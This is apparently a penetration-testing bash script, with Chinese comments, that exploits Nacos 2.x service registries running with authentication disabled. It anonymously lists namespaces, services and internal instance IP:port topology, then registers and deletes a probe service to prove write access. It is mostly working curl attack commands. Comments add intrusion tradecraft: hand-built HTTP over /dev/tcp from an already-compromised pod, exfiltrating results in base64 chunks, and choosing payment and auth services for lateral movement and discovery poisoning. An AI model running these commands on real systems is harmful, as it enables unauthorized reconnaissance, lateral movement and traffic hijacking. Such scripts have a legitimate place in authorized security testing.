#!/usr/bin/env bash
# Nacos 2.x naming 注册表 auth_enabled=false → 匿名读服务清单/实例拓扑 + 写侧（服务创建/实例注册）自证
# 用法: bash nacos_2x_authoff_naming_registry.sh <HOST> [PORT] [NAMESPACE] [GROUP]
# 默认只读；写侧只对自建探针名操作，不碰既有服务。
set -u
HOST="${1:?usage: $0 <host> [port] [namespace] [group]}"
PORT="${2:-8848}"
NS="${3:-production}"
GRP="${4:-DEFAULT_GROUP}"
BASE="http://${HOST}:${PORT}"
PROBE="zzprobe_$$"
PROBE_GRP="zzgrp_zzprobe_$$"
hr(){ printf '\n===== %s =====\n' "$1"; }

# ---------------------------------------------------------------------------
# Step 0｜无直连路由：从已控 Pod/跳板内用 /dev/tcp 手搓 HTTP/1.1
#   bash -c 'exec 3<>/dev/tcp/10.x.x.x/8848; \
#     printf "GET /nacos/v1/ns/service/list?pageNo=1&pageSize=200&namespaceId=production&groupName=jtp-app HTTP/1.1\r\nHost: 10.x.x.x:8848\r\nConnection: close\r\n\r\n" >&3; \
#     cat <&3'
# 注意：容器里常无 curl；HTTP 必须带 Host；响应含头，取值时按第一个空行切分。
# 结果回传用 base64 分段塞进响应/外带通道，不要直接反弹 shell。
# ---------------------------------------------------------------------------

hr "1) server/state —— 版本 + 鉴权总开关（核心判据）"
curl -s --noproxy '*' -D - "${BASE}/nacos/v1/console/server/state"
# 期望 200 + {"version":"2.4.3","auth_enabled":"false",...}；auth_enabled=true 则本条不成立。

hr "2) 命名空间枚举（拿到 namespaceId）"
curl -s --noproxy '*' "${BASE}/nacos/v1/console/namespaces"
# 期望 200 + [{"namespace":"production","configCount":N}, ...]；"" = public

hr "3) 服务清单（默认只查 DEFAULT_GROUP，生产多在自定义 group 上）"
curl -s --noproxy '*' \
  "${BASE}/nacos/v1/ns/service/list?pageNo=1&pageSize=200&namespaceId=${NS}&groupName=${GRP}"
# 期望 200 {"count":9,"doms":["mch-service","tms-service",...]}
# 不知道 group 时用 catalog 接口一次拿全：
# curl -s --noproxy '*' "${BASE}/nacos/v1/ns/catalog/services?hasIpCount=true&withInstances=false&pageNo=1&pageSize=100&serviceNameParam=&groupNameParam=&namespaceId=${NS}"

hr "4) 实例拓扑（真实内网 ip:port）"
# 对 3) 返回的每个 doms 执行：
#   curl -s --noproxy '*' "${BASE}/nacos/v1/ns/instance/list?serviceName=<svc>&groupName=${GRP}&namespaceId=${NS}"
# 期望 200 {"name":"GROUP@@svc","hosts":[{"ip":"10.80.141.1","port":8187,"healthy":true,...}, ...]}
# 注意 hosts[].ip 是内网地址：优先挑 pay/upms/auth/risk 类资金与权限服务做后续横向。

hr "5) 写侧自证（需授权；只动自建探针名）"
# 5.1 创建服务
curl -s --noproxy '*' -X POST "${BASE}/nacos/v1/ns/service?namespaceId=${NS}" \
  -d "serviceName=${PROBE}&groupName=${PROBE_GRP}&protectThreshold=0&metadata="
# 期望 "ok"

# 5.2 注册实例（ephemeral=false 持久实例；短时验证也可用 ephemeral=true + 客户端心跳）
curl -s --noproxy '*' -X POST "${BASE}/nacos/v1/ns/instance?namespaceId=${NS}" \
  -d "serviceName=${PROBE}&groupName=${PROBE_GRP}&ip=192.0.2.1&port=1&weight=1&enabled=true&ephemeral=false&healthy=true&clusterName=DEFAULT"
# 期望 "ok"

# 5.3 回读，必须看到 ip=192.0.2.1 port=1
curl -s --noproxy '*' \
  "${BASE}/nacos/v1/ns/instance/list?serviceName=${PROBE}&groupName=${PROBE_GRP}&namespaceId=${NS}"

hr "6) 零影响清理 + 清理判据"
curl -s --noproxy '*' -X DELETE \
  "${BASE}/nacos/v1/ns/instance?serviceName=${PROBE}&groupName=${PROBE_GRP}&ip=192.0.2.1&port=1&ephemeral=false&namespaceId=${NS}"
curl -s --noproxy '*' -X DELETE \
  "${BASE}/nacos/v1/ns/service?serviceName=${PROBE}&groupName=${PROBE_GRP}&namespaceId=${NS}"
curl -s --noproxy '*' -i \
  "${BASE}/nacos/v1/ns/service?serviceName=${PROBE}&groupName=${PROBE_GRP}&namespaceId=${NS}"
# 期望 DELETE 均 "ok"；GET 返回 HTTP 400 "service not found, namespace: ..., serviceName: ..."
# 再核原 group count 未变（如仍 count=9）→ 证明既有服务零增删。

hr "判读"
cat <<'EOF'
成立（读侧，全部满足）:
  - Step1 200 且 "auth_enabled":"false"
  - Step3 200 且 count>0（doms 为真实服务名，不是 SPA/拦截页）
  - Step4 200 且 hosts 非空（含真实内网 ip、port）
写侧成立:
  - Step5 POST service / POST instance 均返回 "ok"
  - Step5.3 回读 hosts 出现自己写入的 ip:port
  - Step6 清理后 GET service 返回 400 service not found、原 group count 不变
定级参考:
  - 仅少量无实例的服务名 → medium（命名空间结构泄露）
  - 生产 group 全量服务 + 资金/管理服务实例内网 ip:port → high（拓扑与依赖画像，
    可直接转横向目标清单）
  - 写侧确认可注册 → 叠加 service discovery poisoning（可劫持网关/服务间流量）→ 评估 critical
    （实际执行对既有服务名注册必须另行授权，且演练后强制清理）
不成立 / 换路径:
  - 401/403 + HTML        → 已开 auth
  - 404                   → Nacos 3.x，改 /v3/console/ns/service/list 一类路径
  - 200 但正文是 HTML/JS  → 代理/CDN 拦截页，加 --noproxy '*' 或换出口
  - service/list count=0  → groupName 不对（默认只查 DEFAULT_GROUP），遍历 group 或改 catalog
  - instance/list 空 hosts→ 服务已下线/实例被摘
EOF